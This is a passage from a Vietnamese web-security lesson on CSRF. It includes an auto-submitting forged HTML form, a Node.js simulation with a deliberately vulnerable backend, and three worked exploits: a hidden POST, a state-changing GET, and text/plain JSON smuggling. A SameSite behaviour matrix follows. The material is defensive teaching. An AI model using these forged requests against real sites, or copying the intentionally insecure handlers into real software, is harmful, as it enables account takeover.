<h2>Khi trình duyệt tự đóng dấu cho tờ đơn của kẻ lạ — CSRF, token và vì sao SameSite đổi cuộc chơi</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>, bạn đã mặc đủ giáp cho cookie phiên để kẻ xấu không thể đọc trộm bằng JavaScript hay nghe lén qua Wi-Fi. Giờ hãy đối mặt một tình huống còn oái oăm hơn: chuyện gì xảy ra nếu kẻ tấn công <em>chẳng hề trộm cookie của bạn</em>, mà lại lừa chính <em>trình duyệt của bạn</em> tự gửi một request giả mạo có dán sẵn con dấu cookie thật lên trên? Kiểu tấn công đó là <strong>CSRF — Cross-Site Request Forgery (giả mạo request liên trang)</strong> — mang mã chuẩn <strong>CWE-352</strong> và nằm trong <strong>OWASP Top 10:2025</strong> dưới mục <strong>A01:2025 Broken Access Control</strong> (Phân quyền hỏng — trước là <strong>A01:2021 Broken Access Control</strong>), đồng thời liên đới <strong>A02:2025 Security Misconfiguration</strong> (Cấu hình bảo mật sai — trước là <strong>A05:2021 Security Misconfiguration</strong>) khi cấu hình thiếu cờ cookie hoặc tắt lớp chống CSRF. Trong bài này, bạn sẽ tự tay khai thác 3 lỗ hổng CSRF cục bộ trên app thử LabFlow, thấy vì sao <code>SameSite=Lax</code> đã đổi cuộc chơi bảo mật web nhưng vẫn còn 5 điểm mù thực tế, tự xây backend phòng thủ đa lớp kết hợp <code>SameSite=Lax</code>, <strong>Fetch Metadata (siêu dữ liệu truy xuất)</strong> <code>Sec-Fetch-Site</code> + kiểm tra chính xác <code>Origin</code>, <strong>Synchronizer Token (token đồng bộ)</strong> và <strong>Signed Double-Submit Cookie (cookie gửi kép có ký HMAC)</strong> trên Node.js/Express/Next.js lẫn Spring Boot, rồi khoá chặt mọi chốt bằng 7 test hồi quy tự động.</p>

<div class="callout warn"><strong>Nguyên tắc đạo đức trước tiên:</strong> mọi demo form giả, <code>GET</code> đổi trạng thái và <code>text/plain</code> giả JSON trong bài này chỉ chạy cục bộ trong chính tiến trình Node.js trên máy bạn với dữ liệu LabFlow giả lập trong bộ nhớ. Tuyệt đối không gửi request giả mạo liên trang vào cổng thông tin trường, web đồ án của bạn bè hay bất kỳ trang web thật nào không thuộc quyền sở hữu và không có văn bản cho phép kiểm thử.</div>

<h3>CSRF là gì — và vì sao chính trình duyệt của bạn lại "tiếp tay" cho kẻ xấu</h3>
<p>Hãy bắt đầu bằng một hình ảnh đời thường cực dễ nhớ. Tưởng tượng công ty bạn có một phòng văn thư quá nhiệt tình: hễ thấy bất kỳ phong bì nào ghi người nhận là phòng kế toán (<code>app.labflow.vn</code>), văn thư <strong>tự động đóng con dấu chữ ký thật của bạn</strong> lên phong bì rồi gửi đi — mà không thèm hỏi xem ai là người gõ tờ đơn bên trong. Một hôm bạn ghé quán cà phê mờ ám (<code>evil-promo.example</code>), có kẻ lén nhét vào khay thư đi của bạn một phong bì điền sẵn: <em>"Gửi Kế toán: đổi email khôi phục của tôi sang hacker@evil-promo.example."</em> Phòng văn thư thấy đúng địa chỉ <code>app.labflow.vn</code> liền tự động đóng con dấu thật của bạn rồi chuyển thẳng tới kế toán. Kế toán nhìn thấy con dấu thật 100%, liền tin sái cổ và làm theo ngay!</p>
<p>Phòng văn thư nhiệt tình thái quá đó chính là <strong>trình duyệt web</strong>, còn con dấu tự động đóng kia là <strong>cookie phiên đăng nhập</strong>. Mỗi khi trình duyệt gửi một request HTTP tới <code>app.labflow.vn</code> — dù là do bạn chủ động bấm nút trong LabFlow hay do một trang web hoàn toàn khác âm thầm gửi một form HTML ẩn tới LabFlow — trình duyệt sẽ tự động đính kèm các cookie khớp quy tắc. Nếu server chỉ nhìn vào cookie mà không kiểm <em>ý định thật sự</em> (request này có đúng xuất phát từ giao diện trang của mình không?), kẻ xấu sẽ điều khiển tài khoản của bạn mà chẳng cần biết mật khẩu hay đọc được cookie.</p>
<p>Hình dung tình huống thật ở trường: bạn đang đăng nhập cổng LabFlow hoặc hệ thống đăng ký môn ở Tab 1. Ở Tab 2, ai đó thả một đường link trong nhóm Discord/Messenger: <em>"Vào xem danh sách học bổng / trang meme này hài lắm!"</em> Bạn bấm mở Tab 2 đúng 2 giây. Ngầm phía sau, Tab 2 tự động gửi một form ẩn tới <code>POST /api/account/email</code> của LabFlow hoặc huỷ luôn lịch đặt phòng lab của bạn. Bạn chẳng hề hay biết cho tới khi tài khoản bị chiếm.</p>
<p><strong>Ba điều kiện để một đòn CSRF kinh điển thành công:</strong></p>
<ol>
  <li><strong>Có một hành động làm thay đổi trạng thái (state-changing action)</strong> đáng để giả mạo (đổi email/mật khẩu, chuyển điểm hoặc tiền, huỷ lịch, nâng quyền admin, thậm chí ép nạn nhân đăng nhập vào tài khoản của kẻ xấu).</li>
  <li><strong>Xác thực dựa trên cookie (hoặc chứng thực trình duyệt tự gửi):</strong> server nhận diện người dùng hoàn toàn dựa vào thứ trình duyệt tự đính kèm — như cookie phiên, cookie JWT <code>HttpOnly</code>, HTTP Basic Auth hay chứng chỉ TLS phía client.</li>
  <li><strong>Không có tham số bí mật khó đoán:</strong> kẻ xấu biết trước mọi trường dữ liệu mà endpoint yêu cầu (ví dụ <code>newEmail</code> hoặc <code>bookingId</code>) và không cần kèm token bí mật nào.</li>
</ol>
<p><strong>Nếu một lập trình viên nghĩ "API của mình dùng <code>POST</code> và nhận JSON chứ không dùng <code>GET</code> — vậy là an toàn rồi!" thì sao?</strong> Đừng vội kết luận! Ngay trong Demo 1 dưới đây, bạn sẽ thấy trang độc có thể tự động gửi form <code>POST</code> liên trang chỉ bằng 5 dòng HTML, và nếu backend parse JSON mà quên kiểm chặt <code>Content-Type: application/json</code>, ngay cả một form HTML với <code>enctype="text/plain"</code> cũng nhét lọt chuỗi JSON hợp lệ qua mặt trình duyệt mà không cần <strong>CORS preflight (yêu cầu kiểm tra trước CORS)</strong>!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Nạn nhân đăng nhập LabFlow</span><span class="lz-d"><code>an_sv</code> đăng nhập vào <code>https://app.labflow.vn</code> và nhận cookie phiên hợp lệ lưu trong trình duyệt.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Nạn nhân mở trang của kẻ xấu</span><span class="lz-d">Ở một tab khác, <code>an_sv</code> mở <code>https://evil-promo.example</code> (link mồi nhử, diễn đàn hay blog bị cài mã).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Form giả tự bắn &amp; trình duyệt gắn cookie</span><span class="lz-d">Trang độc tự động gửi một request ẩn tới <code>app.labflow.vn</code>; nếu luật cookie cho phép, trình duyệt tự đóng dấu <code>Cookie: sid=...</code> lên request đó.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Server tin cookie và đổi dữ liệu</span><span class="lz-d">LabFlow thấy cookie phiên đúng, bỏ qua kiểm tra nguồn gốc và CSRF token, liền âm thầm đổi email của <code>an_sv</code> sang địa chỉ của kẻ xấu.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-1-csrf-a1.webp" alt="Cơ chế tấn công CSRF: trang web độc âm thầm gửi một đơn lệnh ẩn về server đích, trình duyệt của người dùng tự động dán con dấu cookie phiên thật lên request đó, và server tin tưởng thực thi vì thấy cookie hợp lệ."></p>
<p><em>Hình trên:</em> bản chất của tấn công CSRF. Để ý kỹ: kẻ xấu không hề đột nhập server và cũng không đọc được cookie của nạn nhân. Thay vào đó, kẻ xấu mượn chính trình duyệt của nạn nhân làm người đưa thư vô tình đóng con dấu phiên thật lên tờ lệnh giả.</p>

<p><strong>Tuyệt đối không nhầm CSRF với XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>):</strong> người mới rất hay trộn lẫn hai lỗi này khi đi thi và phỏng vấn. Hãy đặt chúng cạnh nhau để nhìn rõ khác biệt:</p>
<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th>XSS (Chèn mã kịch bản liên trang)</th>
      <th>CSRF (Giả mạo request liên trang)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Mã độc chạy ở đâu?</td>
      <td><strong>Ngay trong origin của trang bạn</strong> (<code>app.labflow.vn</code>)</td>
      <td>Trên một <strong>trang web khác</strong> (<code>evil-promo.example</code>) hoặc subdomain anh em</td>
    </tr>
    <tr>
      <td>Chiều niềm tin bị lợi dụng</td>
      <td>Trình duyệt tin mã chạy ra từ trang của bạn</td>
      <td>Server của bạn tin request gửi từ trình duyệt nạn nhân</td>
    </tr>
    <tr>
      <td>Kẻ xấu đọc được response HTTP không?</td>
      <td><strong>Có</strong> — đọc trọn DOM, <code>localStorage</code> và nội dung <code>fetch()</code></td>
      <td><strong>Không</strong> (bị <strong>Same-Origin Policy — chính sách cùng nguồn gốc</strong> chặn, trừ khi cấu hình sai CORS — xem <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>)</td>
    </tr>
    <tr>
      <td>Cờ <code>HttpOnly</code> có chặn được không?</td>
      <td>Giấu chuỗi cookie khỏi JS, nhưng KHÔNG chặn <code>fetch()</code> trong trang</td>
      <td><strong>Không</strong> — chính trình duyệt tự gắn cookie <code>HttpOnly</code> vào request giả!</td>
    </tr>
    <tr>
      <td>Token CSRF có chặn được không?</td>
      <td><strong>Không</strong> — XSS cùng origin đọc thẳng token CSRF từ DOM hoặc API</td>
      <td><strong>Có</strong> — trang khác origin không đọc được token bí mật của trang bạn</td>
    </tr>
  </tbody>
</table>

<p>Đây là hình dáng một form HTML giả tự động gửi nằm trên <code>https://evil-promo.example</code> (đoạn HTML minh hoạ — không chạy trong Node; cùng hành vi với Khai thác 1 ở Demo 1 bên dưới):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Đặt trên https://evil-promo.example/hoc-bong.html (mã minh hoạ PoC) --&gt;</span>
&lt;form id="forged" action="https://app.labflow.vn/api/account/email" method="POST"&gt;
  &lt;input type="hidden" name="newEmail" value="hacker@evil-promo.example" /&gt;
&lt;/form&gt;
&lt;script&gt;
  <span class="tok-comment">// Tự động bắn ngay giây phút nạn nhân mở trang này</span>
  document.getElementById('forged').submit();
&lt;/script&gt;</code></pre>
<p>Hãy để ý hai chi tiết rùng mình trong 6 dòng trên: thứ nhất, nạn nhân chẳng cần bấm bất kỳ nút nào trên trang độc; thứ hai, form HTML dùng <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code> hoặc <code>text/plain</code> được trình duyệt xếp vào nhóm <strong>simple request (request đơn giản)</strong>, nên trình duyệt bắn thẳng sang trang khác ngay lập tức mà <em>không</em> hỏi ý kiến server đích bằng yêu cầu kiểm tra trước <code>OPTIONS</code> (CORS preflight)!</p>

<h3>Thấy tận mắt trên máy bạn: 3 kiểu khai thác CSRF trên app LabFlow bản lỗi</h3>
<p>Giờ hãy chứng minh cả ba đòn CSRF kinh điển ngay cục bộ trong một script Node.js không cần cài thêm gói nào. Chạy <code>chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</code> và nhìn trình duyệt giả lập thực hiện trọn vẹn: (1) form <code>POST</code> ẩn tự submit khi cookie dùng <code>SameSite=None</code> (hoặc trước thời <code>SameSite</code>), (2) đường link <code>GET</code> cấp cao nhất huỷ lịch #42 <em>ngay cả khi</em> đã bật <code>SameSite=Lax</code>, và (3) form <code>enctype="text/plain"</code> nhét lậu JSON hợp lệ vào API chuyển điểm quên kiểm <code>Content-Type</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Chạy cục bộ: node chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// App LabFlow bản CỐ Ý CÓ LỖ để thấy 3 kiểu khai thác CSRF chạy thật trong bộ nhớ.</span>

const users = {
  an_sv: { email: 'an.sv@fpt.edu.vn', points: 100 },
  hacker_sv: { email: 'hacker@evil-promo.example', points: 0 },
};

const bookings = new Map([
  ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
]);

const sessions = new Map([
  ['sid-an-9911', { user: 'an_sv', sameSite: 'None' }],
]);

function parseCookies(cookieHeader = '') {
  const out = {};
  for (const part of cookieHeader.split(';')) {
    const idx = part.indexOf('=');
    if (idx === -1) continue;
    out[part.slice(0, idx).trim()] = part.slice(idx + 1).trim();
  }
  return out;
}

<span class="tok-comment">// Trình duyệt giả lập: tự động đính kèm cookie theo quy tắc SameSite</span>
function simulateBrowserRequest({ fromSite, targetSite, method, path, contentType, body, isTopLevelNav, cookieJar }) {
  const sameSite = cookieJar.sameSite;
  const isCrossSite = fromSite !== targetSite;
  let attachCookie = true;

  if (isCrossSite) {
    if (sameSite === 'Strict') {
      attachCookie = false;
    } else if (sameSite === 'Lax') {
      <span class="tok-comment">// SameSite=Lax chỉ gắn cookie cho điều hướng cấp cao nhất với phương thức an toàn (GET)</span>
      attachCookie = Boolean(isTopLevelNav &amp;&amp; method === 'GET');
    }
  }

  const headers = {
    origin: fromSite,
    'content-type': contentType || '',
  };
  if (attachCookie &amp;&amp; cookieJar.sid) {
    headers.cookie = &#96;sid=&#36;{cookieJar.sid}&#96;;
  }

  return handleVulnerableServer({ method, path, headers, rawBody: body || '' });
}

<span class="tok-comment">// Backend LabFlow bản LỖI: không kiểm CSRF token, không kiểm Origin/Sec-Fetch-Site,</span>
<span class="tok-comment">// cho đổi trạng thái bằng GET, và parse JSON mà bỏ qua Content-Type.</span>
function handleVulnerableServer({ method, path, headers, rawBody }) {
  const parsed = new URL(path, 'https://app.labflow.vn');
  const cookies = parseCookies(headers.cookie);
  const session = cookies.sid ? sessions.get(cookies.sid) : null;

  if (!session) {
    return { status: 401, body: { error: 'Chua dang nhap (khong co cookie)' } };
  }

  <span class="tok-comment">// LỖI 1: Đổi email qua POST form bình thường, chỉ tin Cookie, không kiểm CSRF token</span>
  if (method === 'POST' &amp;&amp; parsed.pathname === '/api/account/email') {
    const params = new URLSearchParams(rawBody);
    const newEmail = params.get('newEmail');
    users[session.user].email = newEmail;
    return { status: 200, body: { ok: true, user: session.user, newEmail } };
  }

  <span class="tok-comment">// LỖI 2: Hủy lịch đặt phòng bằng GET! Ngay cả SameSite=Lax vẫn gửi cookie khi bấm link</span>
  if (method === 'GET' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
    const id = parsed.searchParams.get('id');
    const booking = bookings.get(id);
    if (!booking || booking.owner !== session.user) {
      return { status: 404, body: { error: 'Khong tim thay lich' } };
    }
    booking.status = 'CANCELLED';
    return { status: 200, body: { ok: true, bookingId: id, status: booking.status } };
  }

  <span class="tok-comment">// LỖI 3: API chuyển điểm parse JSON nhưng KHÔNG kiểm Content-Type === application/json</span>
  if (method === 'POST' &amp;&amp; parsed.pathname === '/api/transfer-points') {
    const data = JSON.parse(rawBody);
    const amount = Number(data.points);
    users[session.user].points -= amount;
    users[data.to].points += amount;
    return {
      status: 200,
      body: { ok: true, from: session.user, to: data.to, transferred: amount },
    };
  }

  return { status: 404, body: { error: 'Not found' } };
}

console.log('=== TRANG THAI BAN DAU CUA an_sv ===');
console.log('Email:', users.an_sv.email, '| Diem:', users.an_sv.points, '| Lich #42:', bookings.get('42').status);

console.log('&#92;n=== KHAI THAC 1: FORM HTML GIA TU SUBMIT (SameSite=None / truoc thoi SameSite) ===');
const jarLegacy = { sid: 'sid-an-9911', sameSite: 'None' };
const res1 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'POST',
  path: '/api/account/email',
  contentType: 'application/x-www-form-urlencoded',
  body: 'newEmail=hacker@evil-promo.example',
  isTopLevelNav: true,
  cookieJar: jarLegacy,
});
console.log('Trang doc gui POST form an =&gt; HTTP', res1.status, JSON.stringify(res1.body));
console.log('Email an_sv sau don 1:', users.an_sv.email);

console.log('&#92;n=== KHAI THAC 2: BAT SameSite=Lax NHUNG ENDPOINT HUY LICH DUNG GET ===');
const jarLax = { sid: 'sid-an-9911', sameSite: 'Lax' };
const res2 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'GET',
  path: '/api/bookings/cancel?id=42',
  isTopLevelNav: true,
  cookieJar: jarLax,
});
console.log('Nan nhan bam link doc (top-level GET + SameSite=Lax) =&gt; HTTP', res2.status, JSON.stringify(res2.body));
console.log('Lich #42 sau don 2:', bookings.get('42').status);

console.log('&#92;n=== KHAI THAC 3: LUA API JSON BANG FORM enctype="text/plain" (KHONG CAN PREFLIGHT) ===');
<span class="tok-comment">// Form HTML &lt;input name='{"to":"hacker_sv","points":50,"pad":"' value='"}'&gt; tao ra chuoi JSON hop le voi text/plain</span>
const forgedTextPlainJson = '{"to":"hacker_sv","points":50,"pad":"="}';
const res3 = simulateBrowserRequest({
  fromSite: 'https://evil-promo.example',
  targetSite: 'https://app.labflow.vn',
  method: 'POST',
  path: '/api/transfer-points',
  contentType: 'text/plain',
  body: forgedTextPlainJson,
  isTopLevelNav: true,
  cookieJar: jarLegacy,
});
console.log('Form text/plain gui payload:', forgedTextPlainJson);
console.log('Server parse JSON khong kiem Content-Type =&gt; HTTP', res3.status, JSON.stringify(res3.body));
console.log('Diem an_sv:', users.an_sv.points, '| Diem hacker_sv:', users.hacker_sv.points);</code></pre>

<div class="out">=== TRANG THAI BAN DAU CUA an_sv ===
Email: an.sv@fpt.edu.vn | Diem: 100 | Lich #42: ACTIVE

=== KHAI THAC 1: FORM HTML GIA TU SUBMIT (SameSite=None / truoc thoi SameSite) ===
Trang doc gui POST form an =&gt; HTTP 200 {"ok":true,"user":"an_sv","newEmail":"hacker@evil-promo.example"}
Email an_sv sau don 1: hacker@evil-promo.example

=== KHAI THAC 2: BAT SameSite=Lax NHUNG ENDPOINT HUY LICH DUNG GET ===
Nan nhan bam link doc (top-level GET + SameSite=Lax) =&gt; HTTP 200 {"ok":true,"bookingId":"42","status":"CANCELLED"}
Lich #42 sau don 2: CANCELLED

=== KHAI THAC 3: LUA API JSON BANG FORM enctype="text/plain" (KHONG CAN PREFLIGHT) ===
Form text/plain gui payload: {"to":"hacker_sv","points":50,"pad":"="}
Server parse JSON khong kiem Content-Type =&gt; HTTP 200 {"ok":true,"from":"an_sv","to":"hacker_sv","transferred":50}
Diem an_sv: 50 | Diem hacker_sv: 50</div>

<p><em>Giải thích nhanh cú pháp JS:</em> <code>new URL(path, 'https://app.labflow.vn')</code> tách sạch một đường dẫn tương đối như <code>/api/bookings/cancel?id=42</code> thành <code>parsed.pathname</code> và <code>parsed.searchParams.get('id')</code>, còn <code>new URLSearchParams(rawBody)</code> giải mã thân form cổ điển dạng <code>key=value&amp;...</code> ngay bằng API có sẵn của Node — không cần cài thư viện ngoài.</p>
<p>Nhìn kỹ <strong>Khai thác 3</strong> trong output trên — chiêu này làm nhiều lập trình viên backend có kinh nghiệm cũng phải giật mình! Khi trình duyệt gửi một form HTML có <code>enctype="text/plain"</code>, nó ghép từng trường theo đúng dạng <code>name=value</code> mà KHÔNG mã hoá URL. Nên nếu kẻ xấu đặt <code>name='{"to":"hacker_sv","points":50,"pad":"'</code> và <code>value='"}'</code>, trình duyệt sẽ gửi nguyên xi chuỗi <code>{"to":"hacker_sv","points":50,"pad":"="}</code> kèm header <code>Content-Type: text/plain</code>. Chuỗi đó là JSON hợp lệ 100%! Nếu server gọi <code>JSON.parse(rawBody)</code> bừa hoặc cấu hình <code>express.json({ type: '*/*' })</code> mà không từ chối các <code>Content-Type</code> khác <code>application/json</code>, kẻ xấu vừa đi vòng qua CORS preflight và giả mạo API JSON chỉ bằng một form HTML thuần!</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Backend mình dùng <code>POST</code> và JSON, form HTML thường không thể tấn công CSRF được!"</strong> Sai ở cả hai vế. Thứ nhất, form HTML thường bắn được <code>POST</code> liên trang với kiểu <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code> hoặc <code>text/plain</code> mà <strong>không hề có bước CORS preflight</strong>. Thứ hai, nếu bộ parse phía server nhận cả <code>text/plain</code> (hoặc dấu sao <code>*/*</code>) rồi đưa vào <code>JSON.parse()</code>, một form <code>enctype="text/plain"</code> khéo léo sẽ tạo ra JSON hợp lệ! Luôn kiểm chặt <code>Content-Type: application/json</code> (trả <code>415 Unsupported Media Type</code> nếu sai) <em>và</em> ghép thêm lớp chống CSRF thực thụ.</p></div>

<h3>Vì sao SameSite=Lax đổi cuộc chơi — và 5 điểm mù nó vẫn để hở</h3>
<p>Suốt hơn một thập kỷ, CSRF lan tràn khắp web vì trình duyệt mang một hành vi mặc định cực kỳ dễ bị lợi dụng: <strong>cookie không ghi thuộc tính <code>SameSite</code> sẽ được tự động đính kèm vào MỌI request liên trang</strong> (tương đương <code>SameSite=None</code> ngày nay). Chỉ cần một route quên kiểm CSRF token, bất kỳ tab độc nào cũng âm thầm điều khiển được tài khoản nạn nhân.</p>
<p>Bắt đầu từ năm 2020 — mở màn bằng Chrome 80, sau đó là Edge và các trình duyệt nhân Chromium theo dự thảo chuẩn RFC 6265bis — Chromium đổi hành vi mặc định khi bỏ trống thuộc tính <code>SameSite</code> sang <strong><code>SameSite=Lax</code></strong>. Tuy nhiên, <strong>Firefox và Safari không mặc định <code>SameSite=Lax</code></strong> khi bạn bỏ trống, nên bạn <strong>luôn phải ghi tường minh <code>SameSite=Lax</code></strong> trong <code>Set-Cookie</code> (khi ghi tường minh, mọi trình duyệt hiện đại đều thực thi nhất quán). Đây là cách <code>SameSite=Lax</code> tường minh thay đổi luật chơi:</p>
<ul>
  <li><strong>Request ngầm và form <code>POST</code> liên trang bị tước cookie:</strong> một <code>&lt;form method="POST"&gt;</code> ẩn tự gửi, lệnh <code>fetch()</code> chạy nền hay thẻ <code>&lt;img&gt;</code> bắn từ <code>evil-promo.example</code> không còn mang theo cookie phiên <code>SameSite=Lax</code> nữa. Khi cookie khai báo tường minh <code>SameSite=Lax</code> (và trên trình duyệt nhân Chromium theo mặc định mới sau cửa sổ 2 phút), lớp tấn công CSRF dạng form <code>POST</code> liên trang phổ biến nhất bị chặn ngay từ trình duyệt!</li>
  <li><strong>Điều hướng cấp cao nhất bằng <code>GET</code> vẫn mượt:</strong> khi bạn bấm một đường link tới <code>https://app.labflow.vn/rooms/B301</code> từ Gmail, Messenger hay Google Tìm kiếm, trình duyệt thực hiện điều hướng cấp cao nhất (top-level navigation) với <code>GET</code> và <em>vẫn gửi</em> cookie <code>SameSite=Lax</code> để bạn giữ nguyên trạng thái đăng nhập (khác với <code>SameSite=Strict</code> khiến bạn trông như bị đăng xuất mỗi lần bấm link từ ngoài vào).</li>
</ul>

<p><strong>Vậy vì sao <code>SameSite=Lax</code> CHƯA PHẢI dấu chấm hết cho CSRF?</strong> Hãy chạy Demo 2 (<code>chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</code>) để xem trọn ma trận quyết định của trình duyệt qua 6 tình huống — soi thật kỹ Tình huống 4, 5 và 6:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</span>
<span class="tok-comment">// Chạy cục bộ: node chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</span>
<span class="tok-comment">// Mô phỏng ma trận quyết định của trình duyệt với SameSite, Sec-Fetch-Site và Origin qua 6 tình huống.</span>

function getSite(origin) {
  const u = new URL(origin);
  const parts = u.hostname.split('.');
  <span class="tok-comment">// Rút gọn minh họa eTLD+1 cho các tên miền mẫu (.vn, .example)</span>
  const registrable = parts.slice(-2).join('.');
  return &#96;&#36;{u.protocol}//&#36;{registrable}&#96;;
}

function browserDecision({ mode, fromOrigin, targetOrigin, method, isTopLevelNav, cookieAgeSec = 300 }) {
  const sameOrigin = fromOrigin === targetOrigin;
  const sameSite = getSite(fromOrigin) === getSite(targetOrigin);

  <span class="tok-comment">// Sec-Fetch-Site trình duyệt tự gắn (JS trang độc không thể giả mạo)</span>
  const secFetchSite = sameOrigin ? 'same-origin' : sameSite ? 'same-site' : 'cross-site';

  let sendCookie = false;
  if (sameSite) {
    sendCookie = true;
  } else if (mode === 'None') {
    sendCookie = true;
  } else if (mode === 'Strict') {
    sendCookie = false;
  } else if (mode === 'Lax-explicit') {
    sendCookie = Boolean(isTopLevelNav &amp;&amp; method === 'GET');
  } else if (mode === 'Omitted-Chrome') {
    <span class="tok-comment">// Ngoại lệ Lax+POST 2 phút của Chrome khi thiếu thuộc tính SameSite tường minh</span>
    const inGraceWindow = isTopLevelNav &amp;&amp; method === 'POST' &amp;&amp; cookieAgeSec &lt;= 120;
    sendCookie = Boolean((isTopLevelNav &amp;&amp; method === 'GET') || inGraceWindow);
  }

  return { sendCookie: sendCookie ? 'GUI' : 'CHAN', secFetchSite };
}

const scenarios = [
  {
    name: '1. Form POST binh thuong trong app',
    fromOrigin: 'https://app.labflow.vn',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: false,
    cookieAgeSec: 300,
  },
  {
    name: '2. Bam link tu email vao trang xem phong (GET)',
    fromOrigin: 'https://mail.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'GET',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '3. Form POST gia tu trang doc (sau 5 phut)',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '4. Form POST gia trong 90 giay dau sau login',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 90,
  },
  {
    name: '5. Link doc goi GET /api/bookings/cancel?id=42',
    fromOrigin: 'https://evil-promo.example',
    targetOrigin: 'https://app.labflow.vn',
    method: 'GET',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
  {
    name: '6. Subdomain bi XSS (promo.labflow.vn -&gt; app.labflow.vn)',
    fromOrigin: 'https://promo.labflow.vn',
    targetOrigin: 'https://app.labflow.vn',
    method: 'POST',
    isTopLevelNav: true,
    cookieAgeSec: 300,
  },
];

console.log('=== MA TRAN SAMESITE &amp; SEC-FETCH-SITE QUA 6 TINH HUONG ===');
for (const s of scenarios) {
  const none = browserDecision({ mode: 'None', ...s });
  const omitted = browserDecision({ mode: 'Omitted-Chrome', ...s });
  const lax = browserDecision({ mode: 'Lax-explicit', ...s });
  const strict = browserDecision({ mode: 'Strict', ...s });
  console.log(&#96;&#92;n&#36;{s.name}&#96;);
  console.log(&#96;  Tu: &#36;{s.fromOrigin} -&gt; &#36;{s.targetOrigin} [&#36;{s.method}]&#96;);
  console.log(&#96;  Sec-Fetch-Site: &#36;{lax.secFetchSite}&#96;);
  console.log(&#96;  None: &#36;{none.sendCookie} | Bo trong (Chrome): &#36;{omitted.sendCookie} | Lax (ro rang): &#36;{lax.sendCookie} | Strict: &#36;{strict.sendCookie}&#96;);
}</code></pre>

<div class="out">=== MA TRAN SAMESITE &amp; SEC-FETCH-SITE QUA 6 TINH HUONG ===

1. Form POST binh thuong trong app
  Tu: https://app.labflow.vn -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: same-origin
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: GUI

2. Bam link tu email vao trang xem phong (GET)
  Tu: https://mail.example -&gt; https://app.labflow.vn [GET]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: CHAN

3. Form POST gia tu trang doc (sau 5 phut)
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): CHAN | Lax (ro rang): CHAN | Strict: CHAN

4. Form POST gia trong 90 giay dau sau login
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): CHAN | Strict: CHAN

5. Link doc goi GET /api/bookings/cancel?id=42
  Tu: https://evil-promo.example -&gt; https://app.labflow.vn [GET]
  Sec-Fetch-Site: cross-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: CHAN

6. Subdomain bi XSS (promo.labflow.vn -&gt; app.labflow.vn)
  Tu: https://promo.labflow.vn -&gt; https://app.labflow.vn [POST]
  Sec-Fetch-Site: same-site
  None: GUI | Bo trong (Chrome): GUI | Lax (ro rang): GUI | Strict: GUI</div>

<p>Đọc lại thật kỹ Tình huống 4, 5 và 6 — chúng phơi bày trọn vẹn <strong>5 điểm mù thực tế nếu bạn chỉ dựa vào mỗi <code>SameSite</code></strong>:</p>
<ol>
  <li><strong>Điểm mù #1 — Endpoint <code>GET</code> làm đổi dữ liệu (hoặc ghi đè phương thức <code>_method</code>):</strong> Tình huống 5 chứng minh bấm một đường link cấp cao nhất tới <code>GET /api/bookings/cancel?id=42</code> vẫn gửi kèm cookie <code>SameSite=Lax</code>! Tệ hơn, một số framework cũ bật middleware ghi đè phương thức (kiểu <code>GET /bookings/42?_method=DELETE</code>), khiến một cú bấm link <code>GET</code> biến thành lệnh xoá <code>DELETE</code>. Tuyệt đối không bao giờ đổi trạng thái trên <code>GET</code>, <code>HEAD</code> hay <code>OPTIONS</code>.</li>
